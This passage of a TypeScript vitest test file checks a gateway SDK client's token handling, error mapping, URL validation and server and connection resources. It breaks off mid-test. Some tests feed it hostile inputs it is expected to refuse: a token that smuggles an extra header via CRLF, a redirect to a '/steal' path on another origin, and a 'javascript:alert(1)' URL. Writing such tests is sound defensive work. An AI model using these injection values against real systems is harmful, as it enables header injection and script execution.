import type { FundusError } from "@fundusstack/platform-sdk/core";
import { http, HttpResponse } from "msw";
import { setupServer } from "msw/node";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import {
  bearerToken as bearerTokenResult,
  collect,
  createGatewayClient as createClientOfResults,
  type ICreateGatewayClientArgs,
  moduleFetch,
  type IServerChanges,
  type IServerCredentialsChanges,
  type IServerRegistration,
} from "@fundusstack/gateway-sdk";
import { unwrapped } from "./support/unwrapped.ts";
import { valueOfResult } from "./support/valueOfResult.ts";

/** `bearerToken` for the tests: the transport, or its error thrown. */
function bearerToken(token: Parameters<typeof bearerTokenResult>[0]) {
  return valueOfResult(bearerTokenResult(token));
}

/** `createGatewayClient` for the tests: each method gives its value and throws its error. */
function createGatewayClient(input: ICreateGatewayClientArgs) {
  return unwrapped(createClientOfResults(input));
}

/** A request the stub gateway received. */
interface StubRequest {
  readonly method: string;
  readonly url: URL;
  /** The request headers, by lowercase name. */
  readonly headers: Readonly<Record<string, string>>;
  /** The request body as text; empty without one. */
  readonly body: string;
}

/** What the stub gateway answers. */
interface StubAnswer {
  readonly status: number;
  readonly body?: unknown;
  readonly headers?: Record<string, string>;
}

/** The local HTTP stub of the tenant origin (platform proxy and gateway) a test talks to. */
interface StubGateway {
  /** The stub's origin, `https://<name>.test`. */
  readonly url: string;
  /** Every request, in order. */
  readonly requests: StubRequest[];
  /** Answers the requests to one path. */
  readonly answer: (path: string, handler: (request: StubRequest) => StubAnswer) => void;
}

/** An origin that cannot be reached: every request to it fails as a network error. */
const UNREACHABLE = "https://unreachable.test";

/** The path under test. */
const ME = "/api/gateway/v1/me";

/** A `callers` document as the gateway answers `GET /v1/me`. */
const CALLER_DOCUMENT = {
  data: {
    type: "callers",
    id: "usr_1",
    attributes: { tenantId: "ten_A1", principalType: "user", actingClientId: null },
  },
};

/** Answers the requests to `origin` with MSW, as the stub gateway at that origin. */
function stubAt(origin: string): StubGateway {
  const handlers = new Map<string, (request: StubRequest) => StubAnswer>();
  const requests: StubRequest[] = [];
  network.use(
    http.all(`${origin}/*`, async ({ request: incoming }) => {
      const request: StubRequest = {
        method: incoming.method,
        url: new URL(incoming.url),
        headers: Object.fromEntries(incoming.headers),
        body: await incoming.text(),
      };
      requests.push(request);
      const answer = handlers.get(request.url.pathname)?.(request) ?? { status: 404 };
      return new HttpResponse(
        typeof answer.body === "string" || answer.body === undefined
          ? answer.body
          : JSON.stringify(answer.body),
        { status: answer.status, headers: { "content-type": "application/vnd.api+json", ...answer.headers } },
      );
    }),
  );
  return { url: origin, requests, answer: (path, handler) => handlers.set(path, handler) };
}

/** The mocked network: every request the tests make goes to a stub; any other is an error. */
const network = setupServer(http.all(`${UNREACHABLE}/*`, () => HttpResponse.error()));

/** The tenant origin under test. */
let gateway: StubGateway;
/** Another origin, where a followed redirect would arrive. */
let destination: StubGateway;

beforeAll(() => network.listen({ onUnhandledFrame: "error" }));

beforeEach(() => {
  gateway = stubAt("https://gateway.test");
  destination = stubAt("https://destination.test");
});

afterEach(() => network.resetHandlers());

afterAll(() => network.close());

/**
 * The error a promise rejects with: a `FundusError`, recognised by its name,
 * as the console does, since `@fundusstack/platform-sdk/api` throws the class of
 * the `@fundusstack/platform-sdk/core` version it depends on.
 */
async function rejectionOf(promise: Promise<unknown>): Promise<FundusError> {
  try {
    await promise;
  } catch (error) {
    if (error instanceof Error && error.name === "FundusError") return error as FundusError;
    throw error;
  }
  throw new Error("The promise resolved.");
}

/** Pinned hashes of two tool definitions. */
const HASH_A = "a".repeat(64);
const HASH_B = "b".repeat(64);

describe("createGatewayClient with a bearer token", () => {
  it("reads the caller through the platform proxy's path with the token", async () => {
    gateway.answer(ME, () => ({ status: 200, body: CALLER_DOCUMENT }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const caller = await client.me.get();

    expect(caller).toEqual({ id: "usr_1", tenantId: "ten_A1", principalType: "user", actingClientId: null });
    const [request] = gateway.requests;
    expect(request?.method).toBe("GET");
    expect(request?.url.pathname).toBe(ME);
    expect(request?.headers.authorization).toBe("Bearer fcat_secret");
    expect(request?.headers.accept).toBe("application/vnd.api+json");
  });

  it("sends the token without the browser's cookies, so only the token authenticates", async () => {
    const sent: Request[] = [];
    const client = createGatewayClient({
      tenantUrl: "https://acme.example.com",
      transport: bearerToken("fcat_secret"),
      fetch: async (request) => {
        sent.push(request);
        return Response.json(CALLER_DOCUMENT);
      },
    });

    await client.me.get();

    expect(sent[0]?.credentials).toBe("omit");
    expect(sent[0]?.redirect).toBe("error");
    expect(sent[0]?.headers.get("authorization")).toBe("Bearer fcat_secret");
  });

  it("reads a token function before every request", async () => {
    gateway.answer(ME, () => ({ status: 200, body: CALLER_DOCUMENT }));
    const tokens = ["fcat_one", "fcat_two"];
    const client = createGatewayClient({
      tenantUrl: gateway.url,
      transport: bearerToken(async () => tokens.shift() ?? ""),
    });

    await client.me.get();
    await client.me.get();

    expect(gateway.requests.map((request) => request.headers.authorization)).toEqual([
      "Bearer fcat_one",
      "Bearer fcat_two",
    ]);
  });

  it("refuses a token that cannot stand in a header before anything is sent", async () => {
    const client = createGatewayClient({
      tenantUrl: gateway.url,
      transport: bearerToken(() => "fcat_one\r\nx-injected: yes"),
    });

    const error = await rejectionOf(client.me.get());

    expect(error.code).toBe("unauthenticated");
    expect(gateway.requests).toHaveLength(0);
    expect(bearerTokenResult("")).toMatchObject({ isOk: false, error: { code: "bad_request", status: 400 } });
  });

  it("fails a request whose token function throws, sending nothing", async () => {
    const client = createGatewayClient({
      tenantUrl: gateway.url,
      transport: bearerToken(async () => {
        throw new Error("The secret store is sealed.");
      }),
    });

    const error = await rejectionOf(client.me.get());

    expect([error.code, error.status]).toEqual(["unauthenticated", 401]);
    expect(gateway.requests).toHaveLength(0);
  });

  it("maps a JSON:API error document to FundusError with every error and Retry-After", async () => {
    gateway.answer(ME, () => ({
      status: 429,
      headers: { "retry-after": "7" },
      body: {
        errors: [
          { status: "429", code: "rate_limited", title: "Too many requests", detail: "Slow down." },
          { code: "rate_limited", source: { header: "Authorization" } },
        ],
      },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.me.get());

    expect(error.code).toBe("rate_limited");
    expect(error.status).toBe(429);
    expect(error.message).toBe("Slow down.");
    expect(error.details).toEqual({
      errors: [
        { code: "rate_limited", detail: "Slow down." },
        { code: "rate_limited", source: { header: "Authorization" } },
      ],
      retryAfter: 7,
    });
  });

  it("maps an error answer without a document by its status", async () => {
    gateway.answer(ME, () => ({ status: 401, body: "" }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.me.get());

    expect(error.code).toBe("unauthenticated");
    expect(error.status).toBe(401);
  });

  it("refuses a success answer that is not the documented body", async () => {
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });
    gateway.answer(ME, () => ({ status: 200, body: { data: { ...CALLER_DOCUMENT.data, type: "users" } } }));
    const wrongType = await rejectionOf(client.me.get());
    gateway.answer(ME, () => ({ status: 200, body: { data: { ...CALLER_DOCUMENT.data, attributes: {} } } }));
    const noAttributes = await rejectionOf(client.me.get());
    gateway.answer(ME, () => ({
      status: 200,
      body: {
        data: {
          ...CALLER_DOCUMENT.data,
          attributes: { ...CALLER_DOCUMENT.data.attributes, principalType: "admin" },
        },
      },
    }));
    const wrongPrincipalType = await rejectionOf(client.me.get());
    gateway.answer(ME, () => ({ status: 200, body: "<html>proxy</html>" }));
    const notJson = await rejectionOf(client.me.get());

    expect([wrongType.code, wrongType.status]).toEqual(["internal", 502]);
    expect([notJson.code, notJson.status]).toEqual(["internal", 502]);
    expect([noAttributes.code, wrongPrincipalType.code]).toEqual(["internal", "internal"]);
  });

  it.each([
    ["another origin", (): string => `${destination.url}/steal`],
    ["the same origin", (): string => "/api/gateway/v1/elsewhere"],
  ])("does not follow a redirect to %s, which would carry the token along", async (_, location) => {
    gateway.answer(ME, () => ({ status: 302, headers: { location: location() } }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.me.get());

    expect([error.code, error.status]).toEqual(["unavailable", 503]);
    expect(gateway.requests.map((request) => request.url.pathname)).toEqual([ME]);
    expect(destination.requests).toHaveLength(0);
  });

  it("fails with unavailable when the tenant origin cannot be reached", async () => {
    const client = createGatewayClient({
      tenantUrl: UNREACHABLE,
      transport: bearerToken("fcat_secret"),
    });

    const error = await rejectionOf(client.me.get());

    expect([error.code, error.status]).toEqual(["unavailable", 503]);
  });

  it("aborts a request with its signal", async () => {
    gateway.answer(ME, () => ({ status: 200, body: CALLER_DOCUMENT }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.me.get({ signal: AbortSignal.abort() }));

    expect([error.code, error.status]).toEqual(["client_closed_request", 499]);
  });

  it.each([
    ["a path", "https://acme.example.com/api"],
    ["a query", "https://acme.example.com/?x=1"],
    ["user info", "https://user:pass@acme.example.com"],
    ["no URL", "acme.example.com"],
    ["another scheme", "ftp://acme.example.com"],
    ["plain HTTP to another host", "http://acme.example.com"],
  ])("refuses a tenant URL with %s on every request, sending nothing", async (_, tenantUrl) => {
    const sent: Request[] = [];
    const client = createGatewayClient({
      tenantUrl,
      transport: bearerToken("fcat_secret"),
      fetch: async (request) => {
        sent.push(request);
        return Response.json(CALLER_DOCUMENT);
      },
    });

    const error = await rejectionOf(client.me.get());

    expect([error.code, error.status]).toEqual(["bad_request", 400]);
    expect(sent).toHaveLength(0);
  });

  it("does not repeat a refused tenant URL, which may hold a secret", async () => {
    const client = createGatewayClient({
      tenantUrl: "https://user:hunter2@acme.example.com/?token=abc",
      transport: bearerToken("fcat_secret"),
    });

    const error = await rejectionOf(client.me.get());

    expect(error.message).not.toMatch(/hunter2|token=abc/u);
  });
});

describe("createGatewayClient with moduleFetch", () => {
  it("sends requests through the module's fetch without a token", async () => {
    const sent: Request[] = [];
    const client = createGatewayClient({
      tenantUrl: "https://acme.example.com",
      transport: moduleFetch(async (request) => {
        sent.push(request);
        return Response.json(CALLER_DOCUMENT);
      }),
    });

    const caller = await client.me.get();

    expect(caller.id).toBe("usr_1");
    expect(sent[0]?.url).toBe("https://acme.example.com/api/gateway/v1/me");
    expect(sent[0]?.headers.has("authorization")).toBe(false);
    expect(sent[0]?.redirect).toBe("error");
  });

  it("keeps a FundusError the module's fetch throws, also one of another copy of core", async () => {
    const foreign = Object.assign(new Error("Not permitted."), {
      name: "FundusError",
      code: "forbidden",
      status: 403,
      details: { errors: [{ code: "forbidden" }] },
    });
    const client = createGatewayClient({
      tenantUrl: "https://acme.example.com",
      transport: moduleFetch(async () => {
        throw foreign;
      }),
    });

    const error = await rejectionOf(client.me.get());

    expect(error).toMatchObject({
      code: "forbidden",
      status: 403,
      details: { errors: [{ code: "forbidden" }] },
    });
  });
});

describe("gateway", () => {
  /** The path of the gateway resource. */
  const GATEWAY = "/api/gateway/v1/gateway";

  it("provisions the tenant's gateway with an Idempotency-Key", async () => {
    gateway.answer(GATEWAY, () => ({
      status: 201,
      body: {
        data: { type: "gateways", id: "ten_A1", attributes: { createdAt: "2026-12-02T08:00:00.000Z" } },
      },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const provisioned = await client.gateway.create({ idempotencyKey: "key-1" });

    expect(provisioned).toEqual({ id: "ten_A1", createdAt: "2026-12-02T08:00:00.000Z" });
    const [request] = gateway.requests;
    expect(request?.method).toBe("POST");
    expect(request?.url.pathname).toBe(GATEWAY);
    expect(request?.headers["idempotency-key"]).toBe("key-1");
  });

  it("fails with the gateway's error when the gateway exists", async () => {
    gateway.answer(GATEWAY, () => ({
      status: 409,
      body: { errors: [{ status: "409", code: "gateway_exists", title: "Conflict" }] },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.gateway.create());

    expect(error.status).toBe(409);
  });

  it("refuses an answer without a valid createdAt", async () => {
    gateway.answer(GATEWAY, () => ({
      status: 201,
      body: { data: { type: "gateways", id: "ten_A1", attributes: { createdAt: "yesterday" } } },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.gateway.create());

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });
});

describe("connections", () => {
  /** The path of the connection authorizations. */
  const AUTHORIZATIONS = "/api/gateway/v1/connection-authorizations";
  const SERVER_ID = "0193a000-0000-7001-8000-000000000001";

  it("starts connecting the caller's account with an Idempotency-Key", async () => {
    gateway.answer(AUTHORIZATIONS, () => ({
      status: 201,
      body: {
        data: {
          type: "connection-authorizations",
          id: "0193a000-0000-7007-8000-000000000001",
          attributes: {
            serverId: SERVER_ID,
            authorizationUrl: "https://auth.example.com/authorize?state=s",
            expiresAt: "2026-12-02T08:10:00.000Z",
          },
        },
      },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const authorization = await client.connections.create(SERVER_ID, { idempotencyKey: "key-2" });

    expect(authorization).toEqual({
      id: "0193a000-0000-7007-8000-000000000001",
      serverId: SERVER_ID,
      authorizationUrl: "https://auth.example.com/authorize?state=s",
      expiresAt: "2026-12-02T08:10:00.000Z",
    });
    const [request] = gateway.requests;
    expect(request?.method).toBe("POST");
    expect(request?.headers["idempotency-key"]).toBe("key-2");
    expect(JSON.parse(request?.body ?? "")).toEqual({
      data: { type: "connection-authorizations", attributes: { serverId: SERVER_ID } },
    });
  });

  it.each(["not a url", "javascript:alert(1)", "http://auth.example.com/authorize"])(
    "refuses an authorization URL a browser must not open: %s",
    async (authorizationUrl) => {
      gateway.answer(AUTHORIZATIONS, () => ({
        status: 201,
        body: {
          data: {
            type: "connection-authorizations",
            id: "0193a000-0000-7007-8000-000000000001",
            attributes: { serverId: SERVER_ID, authorizationUrl, expiresAt: "2026-12-02T08:10:00.000Z" },
          },
        },
      }));
      const client = createGatewayClient({
        tenantUrl: gateway.url,
        transport: bearerToken("fcat_secret"),
      });

      const error = await rejectionOf(client.connections.create(SERVER_ID));

      expect([error.code, error.status]).toEqual(["internal", 502]);
    },
  );

  it("refuses an answer without an authorization URL", async () => {
    gateway.answer(AUTHORIZATIONS, () => ({
      status: 201,
      body: {
        data: {
          type: "connection-authorizations",
          id: "0193a000-0000-7007-8000-000000000001",
          attributes: {
            serverId: SERVER_ID,
            authorizationUrl: "not a url",
            expiresAt: "2026-12-02T08:10:00.000Z",
          },
        },
      },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.connections.create(SERVER_ID));

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });
});

describe("my connections", () => {
  /** The path of the caller's connections. */
  const CONNECTIONS = "/api/gateway/v1/connections";
  const CONNECTION_ID = "0193a000-0000-7006-8000-000000000001";
  const SERVER_ID = "0193a000-0000-7001-8000-000000000001";

  /** A `connections` resource object as the gateway answers it. */
  const CONNECTION = {
    type: "connections",
    id: CONNECTION_ID,
    attributes: {
      serverName: "Wiki",
      status: "active",
      connectedAt: "2026-12-02T08:00:00.000Z",
      lastUsedAt: null,
      scopes: ["read"],
    },
    relationships: { server: { data: { type: "servers", id: SERVER_ID } } },
  };

  it("lists the caller's connections, flat with their server", async () => {
    gateway.answer(CONNECTIONS, () => ({
      status: 200,
      body: { data: [CONNECTION], links: { self: CONNECTIONS } },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const page = await client.connections.page({ filter: { server: [SERVER_ID] } });

    expect(page.items).toEqual([{ id: CONNECTION_ID, ...CONNECTION.attributes, serverId: SERVER_ID }]);
    expect(gateway.requests[0]?.url.searchParams.get("filter[server]")).toBe(SERVER_ID);
  });

  it("refuses a connection whose status it does not know", async () => {
    gateway.answer(CONNECTIONS, () => ({
      status: 200,
      body: {
        data: [{ ...CONNECTION, attributes: { ...CONNECTION.attributes, status: "revoked" } }],
        links: {},
      },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.connections.page());

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });

  it("reads a connection with its ETag", async () => {
    gateway.answer(`${CONNECTIONS}/${CONNECTION_ID}`, () => ({
      status: 200,
      headers: { etag: '"v1"' },
      body: { data: CONNECTION },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const connection = await client.connections.get(CONNECTION_ID);

    expect(connection).toEqual({
      id: CONNECTION_ID,
      ...CONNECTION.attributes,
      serverId: SERVER_ID,
      etag: '"v1"',
    });
  });

  it("revokes a connection with the ETag it was read with", async () => {
    gateway.answer(`${CONNECTIONS}/${CONNECTION_ID}`, () => ({ status: 204 }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    await client.connections.delete(CONNECTION_ID, { ifMatch: '"v1"' });

    expect(gateway.requests.map((request) => [request.method, request.headers["if-match"]])).toEqual([
      ["DELETE", '"v1"'],
    ]);
  });

  it("fails with the gateway's error when the connection is not found", async () => {
    gateway.answer(`${CONNECTIONS}/${CONNECTION_ID}`, () => ({
      status: 404,
      body: { errors: [{ status: "404", code: "not_found", title: "Not Found" }] },
    }));
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(client.connections.delete(CONNECTION_ID, { ifMatch: '"v1"' }));

    expect([error.code, error.status]).toEqual(["not_found", 404]);
  });

  it("refuses an id that is no id of the gateway before sending a request", async () => {
    const client = createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const error = await rejectionOf(
      client.connections.delete("mcn_01kbx2b7a0q9m4ngr5y8h3c6zw", { ifMatch: '"v1"' }),
    );

    expect(error.code).toBe("bad_request");
    expect(gateway.requests).toEqual([]);
  });
});

/** A client of the stub gateway with a bearer token. */
function serversClient(): ReturnType<typeof createGatewayClient> {
  return createGatewayClient({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });
}

describe("servers", () => {
  /** The paths of the servers resource. */
  const SERVERS = "/api/gateway/v1/servers";
  const SERVER_ID = "0193a000-0000-7001-8000-000000000001";
  const SERVER = `${SERVERS}/${SERVER_ID}`;

  /** A `servers` resource object as the gateway answers it. */
  const SERVER_RESOURCE = {
    type: "servers",
    id: SERVER_ID,
    attributes: {
      name: "Jira",
      description: "",
      url: "https://jira.example.com/mcp",
      prefix: "jira",
      owner: { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zu" },
      credentialMode: "none",
      status: "pending_approval",
      isObserved: false,
      discoveryNextStep: null,
      statusReason: null,
      discoveredAt: "2026-12-02T08:00:00.000Z",
      template: null,
      createdAt: "2026-12-02T08:00:00.000Z",
      updatedAt: "2026-12-02T08:00:00.000Z",
    },
  };

  it("registers a server with an Idempotency-Key and returns it with its ETag", async () => {
    gateway.answer(SERVERS, () => ({
      status: 201,
      body: { data: SERVER_RESOURCE },
      headers: { etag: '"v1"' },
    }));

    const server = await serversClient().servers.create(
      {
        name: "Jira",
        url: "https://jira.example.com/mcp",
        prefix: "jira",
        owner: { type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zu" },
        credentialMode: "none",
      },
      { idempotencyKey: "register-jira" },
    );

    expect(server).toMatchObject({ id: SERVER_ID, prefix: "jira", status: "pending_approval", etag: '"v1"' });
    const [request] = gateway.requests;
    expect(request?.method).toBe("POST");
    expect(request?.headers["idempotency-key"]).toBe("register-jira");
    expect(request?.headers["content-type"]).toBe("application/vnd.api+json");
  });

  it("reads a page with the filter, sort and size, and the cursor of the next one", async () => {
    gateway.answer(SERVERS, () => ({
      status: 200,
      body: {
        data: [SERVER_RESOURCE],
        links: { next: `${SERVERS}?page%5Bafter%5D=cursor-2`, prev: null },
      },
    }));

    const page = await serversClient().servers.page({
      filter: { status: ["pending_approval", "discovery_pending"], search: "jira" },
      sort: "-name",
      pageSize: 10,
    });

    expect(page.items.map((server) => server.id)).toEqual([SERVER_ID]);
    expect(page.after).toBe("cursor-2");
    const query = gateway.requests[0]?.url.searchParams;
    expect(query?.get("filter[status]")).toBe("pending_approval,discovery_pending");
    expect(query?.get("filter[search]")).toBe("jira");
    expect(query?.get("sort")).toBe("-name");
    expect(query?.get("page[size]")).toBe("10");
  });

  it("collects every page of a list, or the error that ends it", async () => {
    gateway.answer(SERVERS, (request) =>
      request.url.searchParams.get("page[after]") === null
        ? {
            status: 200,
            body: {
              data: [SERVER_RESOURCE],
              links: { next: `${SERVERS}?page%5Bafter%5D=cursor-2`, prev: null },
            },
          }
        : { status: 200, body: { data: [SERVER_RESOURCE], links: { next: null, prev: null } } },
    );
    const client = createClientOfResults({ tenantUrl: gateway.url, transport: bearerToken("fcat_secret") });

    const servers = await collect(client.servers.list());
    gateway.answer(SERVERS, () => ({
      status: 403,
      body: { errors: [{ status: "403", code: "forbidden" }] },
    }));
    const refused = await collect(client.servers.list());

    expect(servers.isOk && servers.value.map((server) => server.id)).toEqual([SERVER_ID, SERVER_ID]);
    expect(refused).toMatchObject({ isOk: false, error: { code: "forbidden", status: 403 } });
  });

  it("reads one server with its ETag", async () => {
    gateway.answer(SERVER, () => ({
      status: 200,
      body: { data: SERVER_RESOURCE },
      headers: { etag: '"v1"' },
    }));

    const server = await serversClient().servers.get(SERVER_ID);

    expect(server.etag).toBe('"v1"');
    expect(server.owner).toEqual({ type: "user", id: "usr_01kbx2b7a0q9m4ngr5y8h3c6zu" });
  });

  it("refuses a server answered without an ETag", async () => {
    gateway.answer(SERVER, () => ({ status: 200, body: { data: SERVER_RESOURCE } }));

    const error = await rejectionOf(serversClient().servers.get(SERVER_ID));

    expect([error.code, error.status]).toEqual(["internal", 502]);
  });

  it("blocks a server with the status alone and a reason", async () => {
    gateway.answer(SERVER, () => ({
      status: 200,
      body: {
        data: {
          ...SERVER_RESOURCE,
          attributes: { ...SERVER_RESOURCE.attributes, status: "blocked", statusReason: "Leaked token." },
        },
      },
      headers: { etag: '"v2"' },
    }));

    const server = await serversClient().servers.update(
      SERVER_ID,
      { status: "blocked", reason: "Leaked token." },
      { ifMatch: '"v1"' },
    );

    expect([server.status, server.statusReason]).toEqual(["blocked", "Leaked token."]);
    expect(JSON.parse(gateway.requests[0]?.body ?? "")).toEqual({
      data: { type: "servers", id: SERVER_ID, attributes: { status: "blocked", reason: "Leaked token." } },
    });
  });

  it("does not type a status change together with other attributes", () => {
    // @ts-expect-error The status is changed on its own.
    const mixed: IServerChanges = { status: "blocked", name: "Jira" };
    const alone: IServerChanges = { status: "blocked" };
    // @ts-expect-error A reason belongs to a status change.
    const reasonOnly: IServerChanges = { name: "Jira", reason: "Renamed." };
    expect([mixed, alone, reasonOnly]).toHaveLength(3);
  });

  it("switches observe mode with observed alone", async () => {
    gateway.answer(SERVER, () => ({
      status: 200,
      body: { data: { ...SERVER_RESOURCE, attributes: { ...SERVER_RESOURCE.attributes, isObserved: true } } },
      headers: { etag: '"v2"' },
    }));

    const server = await serversClient().servers.update(SERVER_ID, { isObserved: true }, { ifMatch: '"v1"' });

    expect(server.isObserved).toBe(true);
    expect(JSON.parse(gateway.requests[0]?.body ?? "")).toEqual({
      data: { type: "servers", id: SERVER_ID, attributes: { isObserved: true } },
    });
  });

  it("does not type an observe-mode change together with other attributes or the status", () => {
    // @ts-expect-error Observe mode is changed on its own.
    const withName: IServerChanges = { isObserved: true, name: "Jira" };
    // @ts-expect-error Observe mode is changed on its own.
    const withStatus: IServerChanges = { isObserved: true, status: "blocked" };
    const alone: IServerChanges = { isObserved: false };
    expect([withName, withStatus, alone]).toHaveLength(3);
  });

  it("reads a server of a gateway before observe mode as one that enforces", async () => {
    const { isObserved: _isObserved, ...attributes } = SERVER_RESOURCE.attributes;
    gateway.answer(SERVER, () => ({
      status: 200,
      body: { data: { ...SERVER_RESOURCE, attributes } },
      headers: { etag: '"v1"' },
    }));

    const server = await serversClient().servers.get(SERVER_ID);

    expect(server.isObserved).toBe(false);
  });

  it("refuses a server whose observe mode is not a boolean", async () => {
    gateway.answer(SERVER, () => ({
      status: 200,
      body: {
        data: { ...SERVER_RESOURCE, attributes: { ...SERVER_RESOURCE.attributes, isObserved: "yes" } },
      },
      headers: { etag: '"v1"' },
    }));

    const error = await rejectionOf(serversClient().servers.get(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  it("refuses a server whose status it does not know", async () => {
    gateway.answer(SERVER, () => ({
      status: 200,
      body: { data: { ...SERVER_RESOURCE, attributes: { ...SERVER_RESOURCE.attributes, status: "gone" } } },
      headers: { etag: '"v1"' },
    }));

    const error = await rejectionOf(serversClient().servers.get(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  it("updates a server with If-Match and the changed attributes only", async () => {
    gateway.answer(SERVER, () => ({
      status: 200,
      body: { data: SERVER_RESOURCE },
      headers: { etag: '"v2"' },
    }));

    const server = await serversClient().servers.update(SERVER_ID, { name: "Jira" }, { ifMatch: '"v1"' });

    expect(server.etag).toBe('"v2"');
    const [request] = gateway.requests;
    expect(request?.method).toBe("PATCH");
    expect(request?.headers["if-match"]).toBe('"v1"');
    expect(request?.headers["content-type"]).toBe("application/vnd.api+json");
  });

  it("removes a server with If-Match", async () => {
    gateway.answer(SERVER, () => ({ status: 204 }));

    await serversClient().servers.delete(SERVER_ID, { ifMatch: '"v1"' });

    const [request] = gateway.requests;
    expect(request?.method).toBe("DELETE");
    expect(request?.headers["if-match"]).toBe('"v1"');
  });

  it("fails with the gateway's error when a removal is based on an old version", async () => {
    gateway.answer(SERVER, () => ({
      status: 412,
      body: { errors: [{ status: "412", code: "precondition_failed", title: "Precondition Failed" }] },
    }));

    const error = await rejectionOf(serversClient().servers.delete(SERVER_ID, { ifMatch: '"v0"' }));

    expect([error.code, error.status]).toEqual(["precondition_failed", 412]);
  });

  it("lists the tools of a server", async () => {
    gateway.answer(`${SERVER}/tools`, () => ({
      status: 200,
      body: {
        data: [
          {
            type: "tools",
            id: "0193a000-0000-7003-8000-000000000001",
            attributes: {
              name: "search",
              exposedName: "jira__search",
              title: null,
              description: "Searches issues.",
              inputSchema: { type: "object" },
              outputSchema: null,
              annotations: null,
              status: "changed",
              definitionHash: HASH_B,
              approvedDefinitionHash: HASH_A,
              approvedAt: "2026-12-02T08:30:00.000Z",
              createdAt: "2026-12-02T08:00:00.000Z",
              updatedAt: "2026-12-02T08:00:00.000Z",
            },
            relationships: { server: { data: { type: "servers", id: SERVER_ID } } },
          },
        ],
        links: { next: null, prev: null },
      },
    }));

    const tools = [];
    for await (const tool of serversClient().servers.tools(SERVER_ID).list({ sort: "name" }))
      tools.push(tool);

    expect(tools).toEqual([
      {
        id: "0193a000-0000-7003-8000-000000000001",
        name: "search",
        exposedName: "jira__search",
        title: null,
        description: "Searches issues.",
        inputSchema: { type: "object" },
        outputSchema: null,
        annotations: null,
        status: "changed",
        definitionHash: HASH_B,
        approvedDefinitionHash: HASH_A,
        approvedAt: "2026-12-02T08:30:00.000Z",
        createdAt: "2026-12-02T08:00:00.000Z",
        updatedAt: "2026-12-02T08:00:00.000Z",
      },
    ]);
  });

  it("refuses a tool whose status it does not know", async () => {
    gateway.answer(`${SERVER}/tools`, () => ({
      status: 200,
      body: {
        data: [
          {
            type: "tools",
            id: "0193a000-0000-7003-8000-000000000001",
            attributes: {
              name: "search",
              exposedName: "jira__search",
              title: null,
              description: null,
              inputSchema: { type: "object" },
              outputSchema: null,
              annotations: null,
              status: "paused",
              definitionHash: HASH_A,
              approvedDefinitionHash: null,
              approvedAt: null,
              createdAt: "2026-12-02T08:00:00.000Z",
              updatedAt: "2026-12-02T08:00:00.000Z",
            },
          },
        ],
        links: { next: null, prev: null },
      },
    }));

    const error = await rejectionOf(serversClient().servers.tools(SERVER_ID).page());

    expect(error.code).toBe("internal");
  });

  it("refuses a tool without its timestamps", async () => {
    gateway.answer(`${SERVER}/tools`, () => ({
      status: 200,
      body: {
        data: [
          {
            type: "tools",
            id: "0193a000-0000-7003-8000-000000000001",
            attributes: {
              name: "search",
              exposedName: "jira__search",
              title: null,
              description: null,
              inputSchema: { type: "object" },
              outputSchema: null,
              annotations: null,
            },
          },
        ],
        links: { next: null, prev: null },
      },
    }));

    const error = await rejectionOf(serversClient().servers.tools(SERVER_ID).page());

    expect(error.code).toBe("internal");
  });

  it("refuses a server whose credential mode it does not know", async () => {
    gateway.answer(SERVER, () => ({
      status: 200,
      body: {
        data: { ...SERVER_RESOURCE, attributes: { ...SERVER_RESOURCE.attributes, credentialMode: "magic" } },
      },
      headers: { etag: '"v1"' },
    }));

    const error = await rejectionOf(serversClient().servers.get(SERVER_ID));

    expect(error.code).toBe("internal");
  });

  /** A `server-credentials` resource object as the gateway answers it. */
  const CREDENTIALS_RESOURCE = {
    type: "server-credentials",
    id: SERVER_ID,
    attributes: {
      mode: "secret_reference",
      reference: "secret://mcp/JIRA_TOKEN",
      injection: "header",
      headerName: "X-API-Key",
      oauth: null,
      updatedAt: "2026-12-02T08:00:00.000Z",
    },
  };

  it("reads the credential configuration of a server with its ETag", async () => {
    gateway.answer(`${SERVER}/credentials`, () => ({
      status: 200,
      body: { data: CREDENTIALS_RESOURCE },
      headers: { etag: '"c1"' },
    }));

    const credentials = await serversClient().servers.credentials(SERVER_ID);

    expect(credentials).toEqual({ id: SERVER_ID, ...CREDENTIALS_RESOURCE.attributes, etag: '"c1"' });
  });

  it("configures the credential of a server with If-Match and the whole configuration", async () => {
